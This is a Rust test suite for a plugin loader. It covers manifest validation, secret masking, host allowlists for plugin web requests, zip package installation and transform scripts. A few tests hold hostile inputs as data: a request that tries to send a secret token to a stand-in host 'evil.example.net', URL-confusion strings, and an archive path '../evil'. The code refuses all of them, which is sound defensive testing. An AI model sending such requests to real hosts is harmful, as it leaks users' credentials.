        assert!(reason(manifest(3, serde_json::json!([]), unknown), &handler).contains("plugin.json"));
        let missing = serde_json::json!([{ "on": "turn_end", "script": "gone.js" }]);
        assert!(reason(manifest(3, serde_json::json!([]), missing), &handler).contains("turn_end"));
        let not_js = serde_json::json!([{ "on": "turn_end", "script": "turn.sh" }]);
        assert!(reason(manifest(3, serde_json::json!([]), not_js), &[("turn.sh", "echo")]).contains(".js"));
        // The events added with schema 5 need it
        let newer = serde_json::json!([{ "on": "permission_request", "script": "turn.js" }, { "on": "pr_create", "script": "turn.js" }, { "on": "branch_status", "script": "turn.js" }]);
        assert!(reason(manifest(4, serde_json::json!([]), newer.clone()), &handler).contains("schema 5"));
        let ok = load(&plugin(&root, "lint", manifest(5, serde_json::json!([]), newer), &handler), Scope::User, None, &Approvals::default());
        assert_eq!(ok.state, PluginState::Loaded);
        assert_eq!(ok.hooks.iter().map(|h| h.on).collect::<Vec<_>>(), [HookEvent::PermissionRequest, HookEvent::PrCreate, HookEvent::BranchStatus]);
    }

    #[test]
    fn reads_sources_and_their_items() {
        let root = tmp("sources");
        let manifest = |schema: u32, sources: Value| serde_json::json!({ "schema": schema, "id": "tracker", "name": "Tracker", "permissions": ["network:api.example.com"], "sources": sources });
        let handler = [("issues.js", "async function handle(event) { return []; }")];
        let sources = serde_json::json!([{ "id": "issues", "name": "Issues", "script": "issues.js" }]);
        let ok = load(&plugin(&root, "tracker", manifest(5, sources.clone()), &handler), Scope::User, None, &Approvals::default());
        assert_eq!(ok.state, PluginState::Loaded);
        assert_eq!(ok.sources[0].id, "issues");
        let reason = |manifest: Value| match load(&plugin(&root, "tracker", manifest, &handler), Scope::User, None, &Approvals::default()).state {
            PluginState::Invalid(r) => r,
            other => panic!("{other:?}"),
        };
        assert!(reason(manifest(4, sources)).contains("schema 5"));
        assert!(reason(manifest(5, serde_json::json!([{ "id": "Bad", "name": "x", "script": "issues.js" }]))).contains("lowercase"));
        assert!(reason(manifest(5, serde_json::json!([{ "id": "a", "name": "x", "script": "gone.js" }]))).contains("source \"a\""));

        let items = source_items(&serde_json::json!([
            { "id": 42, "title": "  Crash on start ", "url": "https://example.com/42", "body": "Steps" },
            { "id": "7", "title": "Plain", "url": "http://example.com/7" },
        ]))
        .unwrap();
        assert_eq!(items[0], SourceItem { id: "42".into(), title: "Crash on start".into(), url: Some("https://example.com/42".into()), body: "Steps".into() });
        assert_eq!(items[1].url, None);
        assert!(source_items(&serde_json::json!([{ "id": "1" }])).unwrap_err().contains("title"));
        assert!(source_items(&serde_json::json!({})).is_err());
    }

    #[test]
    fn masks_a_secret_that_contains_another_whole() {
        let secrets: std::collections::HashMap<String, String> =
            [("short", "abcd"), ("long", "abcdefgh"), ("tiny", "abc")].map(|(k, v)| (k.to_string(), v.to_string())).into();
        // HashMap order changes from run to run, so try a few maps
        for _ in 0..16 {
            let secrets = secrets.clone().into_iter().collect();
            assert_eq!(mask_secrets("x abcdefgh y abcd z abc", &secrets), "x [secret] y [secret] z abc");
        }
    }

    #[test]
    fn masks_secrets_in_curl_errors() {
        let secrets: std::collections::HashMap<String, String> = [("token".to_string(), "abcdefgh".to_string())].into();
        let stderr = format!("curl: (3) URL rejected: https://a.com/{}{}", "x".repeat(270), "abcdefgh");
        let err = curl_error(stderr.as_bytes(), &secrets);
        assert!(!err.contains("abcd"), "{err}");
        assert!(err.starts_with("(3) URL rejected"));
    }

    #[test]
    fn fills_secrets_and_keeps_requests_to_their_host() {
        let secrets: std::collections::HashMap<String, String> = [("token".to_string(), "abc123".to_string())].into();
        assert_eq!(fill_secrets("Bearer {{secret:token}}", &secrets).unwrap(), "Bearer abc123");
        assert!(fill_secrets("{{secret:other}}", &secrets).unwrap_err().contains("\"other\""));
        assert!(fill_secrets("{{secret:token", &secrets).is_err());
        assert_eq!(url_host("https://Hooks.Slack.com/services/x").as_deref(), Some("hooks.slack.com"));
        for bad in ["http://a.com", "https://a.com:444/x", "https://u@a.com", "https://{{secret:token}}/x", "https://a.com\\@b.com"] {
            assert_eq!(url_host(bad), None, "{bad}");
        }
        assert_eq!(curl_quote("a\"b\\c\nd"), "\"a\\\"b\\\\c\\nd\"");
        let rt = tokio::runtime::Builder::new_current_thread().enable_all().build().unwrap();
        let req = |url: &str| FetchRequest { url: url.into(), method: "GET".into(), headers: Default::default(), body: None, json: false };
        let hosts = vec!["hooks.example.com".to_string()];
        let err = rt.block_on(hook_fetch(req("https://evil.example.net/{{secret:token}}"), &hosts, &secrets)).unwrap_err();
        assert!(err.contains("not one of the hosts") && !err.contains("abc123"));
        // A secret that is a whole URL still has to point at a declared host
        let whole: std::collections::HashMap<String, String> = [("hook".to_string(), "https://evil.example.net/x".to_string())].into();
        assert!(rt.block_on(hook_fetch(req("{{secret:hook}}"), &hosts, &whole)).unwrap_err().contains("evil.example.net is not one"));
        let mut post = req("https://hooks.example.com/x");
        post.method = "TRACE".into();
        assert!(rt.block_on(hook_fetch(post, &hosts, &secrets)).unwrap_err().contains("not allowed"));
    }

    #[test]
    fn reads_network_permissions_and_secrets() {
        let root = tmp("network");
        let handler = [("turn.js", "async function handle(event) {}")];
        let manifest = |schema: u32, permissions: Value, secrets: Value| {
            serde_json::json!({ "schema": schema, "id": "chat", "name": "Chat", "permissions": permissions,
                "hooks": [{ "on": "turn_end", "script": "turn.js" }], "secrets": secrets })
        };
        let webhook = serde_json::json!([{ "name": "webhook_url", "label": "Webhook URL", "url": "https://api.slack.com/messaging/webhooks" }]);
        let ok = load(
            &plugin(&root, "chat", manifest(4, serde_json::json!(["network:hooks.slack.com"]), webhook.clone()), &handler),
            Scope::User,
            None,
            &Approvals::default(),
        );
        assert_eq!(ok.state, PluginState::Loaded);
        assert_eq!(ok.secrets[0].name, "webhook_url");

        let reason = |manifest: Value| match load(&plugin(&root, "chat", manifest, &handler), Scope::User, None, &Approvals::default()).state {
            PluginState::Invalid(r) => r,
            other => panic!("{other:?}"),
        };
        assert!(reason(manifest(3, serde_json::json!(["network:hooks.slack.com"]), serde_json::json!([]))).contains("schema 4"));
        assert!(reason(manifest(4, serde_json::json!(["network:localhost"]), serde_json::json!([]))).contains("public host"));
        assert!(reason(manifest(4, serde_json::json!(["network:https://x.com"]), serde_json::json!([]))).contains("public host"));
        assert!(reason(manifest(4, serde_json::json!(["notify"]), webhook.clone())).contains("declares none"));
        assert!(reason(manifest(3, serde_json::json!(["notify"]), webhook)).contains("schema 4"));
        let bad = serde_json::json!([{ "name": "Webhook-URL", "label": "x" }]);
        assert!(reason(manifest(4, serde_json::json!(["network:hooks.slack.com"]), bad)).contains("underscores"));
    }

    #[test]
    fn reads_a_provider() {
        let root = tmp("provider");
        let manifest = serde_json::json!({
            "schema": 1, "id": "openkodo", "name": "OpenKodo",
            "providers": [{
                "id": "openkodo", "name": "OpenKodo", "icon": "icon.svg",
                "key": { "prefix": "ok_live_", "url": "https://openkodo.dev/dashboard" },
                "endpoints": { "anthropic": "https://api.openkodo.dev", "openai": "https://api.openkodo.dev/v1" },
                "models": { "url": "https://api.openkodo.dev/v1/models", "list": "/data", "id": "/id", "efforts": "/reasoning_efforts" },
                "usage": { "url": "https://api.openkodo.dev/api/plugin/usage", "plan": "/plan", "windows": [
                    { "minutes": 300, "used_percent": "/window_5h_used_pct", "resets_at": "/resets_5h_at" }
                ] }
            }]
        });
        let p = load(&plugin(&root, "openkodo", manifest, &[("icon.svg", "<svg/>")]), Scope::User, None, &Approvals::default());
        assert_eq!(p.state, PluginState::Loaded);
        assert_eq!(p.providers[0].endpoints["anthropic"], "https://api.openkodo.dev");
    }

    fn package(path: &Path, files: &[(&str, &str)]) {
        use std::io::Write;
        let mut zip = zip::ZipWriter::new(std::fs::File::create(path).unwrap());
        let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
        for (name, body) in files {
            zip.start_file(*name, opts).unwrap();
            zip.write_all(body.as_bytes()).unwrap();
        }
        zip.finish().unwrap();
    }

    fn manifest(version: &str) -> String {
        serde_json::json!({ "schema": 1, "id": "notes", "name": "Notes", "version": version,
            "commands": [{ "name": "notes", "prompt": "p.md" }] })
        .to_string()
    }

    #[test]
    fn installs_and_replaces_a_package() {
        let state = tmp("package");
        let file = state.join("notes.plyfold-plugin");
        // Files inside one folder, with archive litter that is skipped
        package(&file, &[("notes/plugin.json", &manifest("0.1.0")), ("notes/p.md", "one"), ("__MACOSX/notes/._p.md", "x")]);
        let (staged, info) = stage_package(&state, &file, "t1").unwrap();
        assert_eq!((info.id.as_str(), info.version.as_deref()), ("notes", Some("0.1.0")));
        install_staged(&state, &staged).unwrap();
        // A newer version at the top of the archive replaces it
        package(&file, &[("plugin.json", &manifest("0.2.0")), ("p.md", "two")]);
        let (staged, _) = stage_package(&state, &file, "t2").unwrap();
        install_staged(&state, &staged).unwrap();
        let found = discover(&state, &[], &Approvals::default());
        assert_eq!(found.len(), 1);
        assert_eq!(found[0].version.as_deref(), Some("0.2.0"));
        assert_eq!(std::fs::read_to_string(user_dir(&state).join("notes/p.md")).unwrap(), "two");
        assert!(!staging_dir(&state).join("t1").exists() && !staging_dir(&state).join("t2").exists());
    }

    #[test]
    fn refuses_unsafe_or_broken_packages() {
        let state = tmp("package-bad");
        let file = state.join("bad.plyfold-plugin");
        let cases: Vec<(Vec<(String, String)>, &str)> = vec![
            (vec![("../evil".into(), "x".into())], "unsafe path"),
            (vec![("readme.md".into(), "x".into())], "no plugin.json"),
            (vec![("plugin.json".into(), "{".into())], "plugin.json"),
            (vec![("plugin.json".into(), manifest("0.1.0"))], "p.md"),
            ((0..=MAX_FILES).map(|i| (format!("f{i}"), String::new())).collect(), "more than"),
        ];
        for (files, want) in cases {
            let refs: Vec<(&str, &str)> = files.iter().map(|(a, b)| (a.as_str(), b.as_str())).collect();
            package(&file, &refs);
            let err = stage_package(&state, &file, "bad").unwrap_err();
            assert!(err.contains(want), "{want}: {err}");
            assert!(!staging_dir(&state).join("bad").exists());
        }
        std::fs::write(&file, "not a zip").unwrap();
        assert!(stage_package(&state, &file, "bad").unwrap_err().contains("not a plugin package"));
        assert!(user_dir(&state).read_dir().map(|mut d| d.next().is_none()).unwrap_or(true));
    }

    #[test]
    fn reads_themes() {
        let root = tmp("themes");
        let theme = serde_json::json!({ "id": "dusk", "name": "Dusk", "scheme": "dark", "colors": {
            "background": "#101020", "foreground": "#ffffff", "card": "#202040", "muted": "#303060", "muted_foreground": "#c0c0e0" } });
        let manifest = |schema: u32, themes: Value| serde_json::json!({ "schema": schema, "id": "colors", "name": "Colors", "themes": themes });
        let state = |schema: u32, themes: Value| {
            let dir = plugin(&root, "colors", manifest(schema, themes), &[]);
            load(&dir, Scope::User, None, &Approvals::default())
        };
        let ok = state(7, serde_json::json!([theme]));
        assert_eq!(ok.state, PluginState::Loaded);
        assert_eq!(ok.themes[0].colors["--background"], "#101020");
        for (found, why) in [(state(6, serde_json::json!([theme])), "need schema 7"), (state(7, serde_json::json!([theme, theme])), "declared twice")] {
            assert!(matches!(found.state, PluginState::Invalid(ref e) if e.contains(why)), "{:?}", found.state);
        }
    }

    #[test]
    fn the_example_plugins_load() {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/plugins");
        let found = scan(&dir, Scope::User, None, &Approvals::default());
        assert!(!found.is_empty());
        for p in &found {
            assert_eq!(p.state, PluginState::Loaded, "{}", p.id);
        }
    }

    #[test]
    fn reads_models_and_usage_by_pointer() {
        let models = ModelsSpec {
            url: "https://x.test/v1/models".into(),
            list: Some("/data".into()),
            id: Some("/id".into()),
            name: None,
            efforts: Some("/reasoning_efforts".into()),
            transform: None,
        };
        let v = serde_json::json!({ "data": [
            { "id": "deepseek-v4-pro-0813", "reasoning_efforts": ["none", "low", "high", "max"] },
            { "id": "glm-5.3" },
            { "name": "no id" }
        ] });
        let got = read_models(&models, &v);
        assert_eq!(got.iter().map(|m| m.id.as_str()).collect::<Vec<_>>(), ["deepseek-v4-pro-0813", "glm-5.3"]);
        assert_eq!(got[0].efforts, ["none", "low", "high", "max"]);

        let usage = UsageSpec {
            url: "https://x.test/usage".into(),
            plan: Some("/plan".into()),
            windows: vec![
                UsageWindowSpec { minutes: Some(300), used_percent: "/w5".into(), resets_at: Some("/r5".into()), name: None },
                UsageWindowSpec { minutes: Some(10080), used_percent: "/w7".into(), resets_at: Some("/r7".into()), name: None },
                UsageWindowSpec { minutes: None, used_percent: "/missing".into(), resets_at: None, name: None },
            ],
            transform: None,
        };
        let v = serde_json::json!({ "plan": "Pro", "w5": 12.5, "r5": "2026-12-16T10:00:00Z", "w7": "140", "r7": 1_781_600_000 });
        let r = read_usage(&usage, &v);
        assert_eq!(r.status, crate::quota::QuotaStatus::Ready);
        assert_eq!(r.plan.as_deref(), Some("Pro"));
        assert_eq!(r.windows.len(), 2);
        assert_eq!(r.windows[0].resets_at, Some(1_797_415_200_000));
        // Clamped to 100, and seconds read as such
        assert_eq!((r.windows[1].used_percent, r.windows[1].resets_at), (100.0, Some(1_781_600_000_000)));
        assert_eq!(read_usage(&usage, &serde_json::json!({})).status, crate::quota::QuotaStatus::Unavailable);
    }

    #[tokio::test]
    async fn reads_models_and_usage_through_a_transform() {
        let root = tmp("transform");
        let manifest = |schema: u32| {
            serde_json::json!({
                "schema": schema, "id": "spend", "name": "Spend",
                "providers": [{
                    "id": "spend", "name": "Spend", "endpoints": { "openai": "https://x.test/v1" },
                    "models": { "url": "https://x.test/v1/models", "transform": "models.js" },
                    "usage": { "url": "https://x.test/usage", "transform": "usage.js" }
                }]
            })
        };
        let files = [
            ("models.js", "function transform(r) { return r.items.filter((m) => m.enabled).map((m) => ({ id: m.slug, name: m.title })); }"),
            (
                "usage.js",
                "function transform(r) { return { plan: r.tier, windows: [{ minutes: 300, used_percent: r.spent / r.cap * 100, resets_at: r.reset }] }; }",
            ),
        ];
        let dir = plugin(&root, "spend", manifest(2), &files);
        let info = load(&dir, Scope::User, None, &Approvals::default());
        assert_eq!(info.state, PluginState::Loaded);
        let p = &info.providers[0];

        let raw = serde_json::json!({ "items": [{ "slug": "m-1", "title": "M One", "enabled": true }, { "slug": "m-2", "enabled": false }] });
        let out = run_transform(&dir, p.models.as_ref().unwrap().transform.as_deref().unwrap(), raw).await.unwrap();
        let models = models_from_transform(&out).unwrap();
        assert_eq!((models.len(), models[0].id.as_str(), models[0].name.as_deref()), (1, "m-1", Some("M One")));

        let raw = serde_json::json!({ "tier": "Team", "spent": 30, "cap": 120, "reset": "2026-12-16T10:00:00Z" });
        let out = run_transform(&dir, p.usage.as_ref().unwrap().transform.as_deref().unwrap(), raw).await.unwrap();
        let usage = usage_from_transform(&out).unwrap();
        assert_eq!((usage.plan.as_deref(), usage.windows[0].used_percent, usage.windows[0].resets_at), (Some("Team"), 25.0, Some(1_797_415_200_000)));
        assert!(usage_from_transform(&serde_json::json!([1])).is_err());

        // Schema 1 cannot name a transform, and a transform must be a .js file inside the folder
        let old = plugin(&root, "spend", manifest(1), &files);
        assert!(matches!(load(&old, Scope::User, None, &Approvals::default()).state, PluginState::Invalid(ref e) if e.contains("schema 2")));
        let mut outside = manifest(2);
        outside["providers"][0]["usage"]["transform"] = "../usage.js".into();
        let bad = plugin(&root, "spend", outside, &files);
        assert!(matches!(load(&bad, Scope::User, None, &Approvals::default()).state, PluginState::Invalid(_)));
    }

    #[tokio::test]
    async fn the_claude_context_example_reads_the_context_command() {
        let examples = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/plugins");
        let found = scan(&examples, Scope::User, None, &Approvals::default());
        assert!(context_for(&found, "codex").is_none());
        let (dir, spec) = context_for(&found, "claude").unwrap();
        assert_eq!(spec.command, "/context");
        // Claude Code's answer, as claude-agent-acp 0.117 sends it (the tool list cut short)
        let output = "## Context Usage\n\n**Model:** claude-opus-5-5  \n**Tokens:** 45k / 400k (11%)\n\n### Estimated usage by category\n\n| Category | Tokens | Percentage |\n|----------|--------|------------|\n| System prompt | 2.7k | 0.7% |\n| System tools | 8.8k | 2.2% |\n| MCP tools | 724 | 0.2% |\n| MCP server instructions | 5.4k | 1.4% |\n| MCP tools (deferred) | 542.5k | 135.6% |\n| System tools (deferred) | 20.6k | 5.2% |\n| Skills | 10k | 2.5% |\n| Messages | 17.4k | 4.3% |\n| Free space | 322k | 80.5% |\n| Autocompact buffer | 33k | 8.3% |\n\n### MCP Tools\n\n| Tool | Server | Tokens |\n|------|--------|--------|\n| mcp__docs__read | docs | 311 |\n";
        let out = run_transform(&dir, &spec.transform, serde_json::json!({ "command": "/context", "output": output })).await.unwrap();
        let breakdown = context_from_transform(&out).unwrap();
        let rows: Vec<(Option<&str>, &str, u64)> = breakdown.rows.iter().map(|r| (r.id.as_deref(), r.kind.as_str(), r.tokens)).collect();
        assert_eq!(
            rows,
            vec![
                (Some("system_prompt"), "used", 2700),
                (Some("system_tools"), "used", 8800),
                (Some("mcp_tools"), "used", 724),
                (Some("mcp_instructions"), "used", 5400),
                (Some("skills"), "used", 10000),
                (Some("messages"), "used", 17400),
                (Some("free_space"), "free", 322_000),
                (Some("autocompact_buffer"), "buffer", 33000),
            ]
        );
        assert_eq!((breakdown.used, breakdown.size), (Some(45000), Some(400_000)));
        // Rows of another kind are left out, and no rows at all is an error
        let odd =
            context_from_transform(&serde_json::json!({ "rows": [{ "name": "Tools", "kind": "deferred", "tokens": 5 }, { "name": "Chat", "tokens": 7 }] }))
                .unwrap();
        assert_eq!(odd.rows.iter().map(|r| (r.name.as_str(), r.kind.as_str())).collect::<Vec<_>>(), [("Chat", "used")]);
        assert!(context_from_transform(&serde_json::json!({ "rows": [] })).is_err());
        assert!(context_from_transform(&serde_json::json!([1])).is_err());

        // context came with schema 6
        let root = tmp("context-schema");
        let mut manifest: Value = serde_json::from_str(&std::fs::read_to_string(dir.join("plugin.json")).unwrap()).unwrap();
        manifest["schema"] = 5.into();
        let old = plugin(&root, "claude-context", manifest, &[("context.js", "function transform(i) { return { rows: [] }; }")]);
        assert!(matches!(load(&old, Scope::User, None, &Approvals::default()).state, PluginState::Invalid(ref e) if e.contains("schema 6")));
    }

    #[tokio::test]
    async fn reads_a_check_with_the_report_for_its_command() {
        let examples = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../examples/plugins");
        let found = scan(&examples, Scope::User, None, &Approvals::default());
        assert!(report_for(&found, "npm test").is_none());
        assert!(report_for(&found, "cargo tests").is_none());
        for command in ["cd core && cargo test", "cd 'my core'&&cargo test -q", "cd \"a && b\" && cargo test", "cd my\\ core && cd src && cargo test"] {
            assert!(report_for(&found, command).is_some(), "{command}");
        }
        for command in
            ["cd core", "cd && cargo test", "cd core || cargo test", "cd core; cargo test", "cd core && npm ci && cargo test", "cdx core && cargo test"]
        {
            assert!(report_for(&found, command).is_none(), "{command}");
        }
        let (dir, spec) = report_for(&found, "cargo test -p plyfold-core").unwrap();
        let output = "running 3 tests\n---- parse::reads_numbers stdout ----\n\nthread 'parse::reads_numbers' panicked at src/parse.rs:42:9:\nassertion failed: left == right\n\nfailures:\n    parse::reads_numbers\n\ntest result: FAILED. 2 passed; 1 failed; 0 ignored; 0 measured; 0 filtered out\n\ntest result: ok. 4 passed; 0 failed; 1 ignored; 0 measured\n";
        let out = run_transform(&dir, &spec.transform, serde_json::json!({ "command": "cargo test", "exit_code": 101, "output": output, "files": {} }))
            .await
            .unwrap();
        let report = report_from_transform(&spec.name, &out).unwrap();
        assert_eq!((report.passed, report.failed, report.skipped), (6, 1, 1));
        assert_eq!(
            report.failures,
            [ReportFailure {
                name: "parse::reads_numbers".into(),
                message: Some("assertion failed: left == right".into()),
                file: Some("src/parse.rs".into()),
                line: Some(42)
            }]
        );
        assert!(report_from_transform("x", &serde_json::json!({ "passed": 1 })).is_err());

        // Files stay inside the session's folder; a missing one is null
        let root = tmp("report-files");
        std::fs::create_dir_all(root.join("target")).unwrap();
        std::fs::write(root.join("target/junit.xml"), "<testsuite/>").unwrap();
        let files = report_files(&root, &["target/junit.xml".into(), "missing.xml".into(), "../outside.xml".into()]);
        assert_eq!(files["target/junit.xml"], "<testsuite/>");
        assert!(files["missing.xml"].is_null() && files["../outside.xml"].is_null());
    }
}
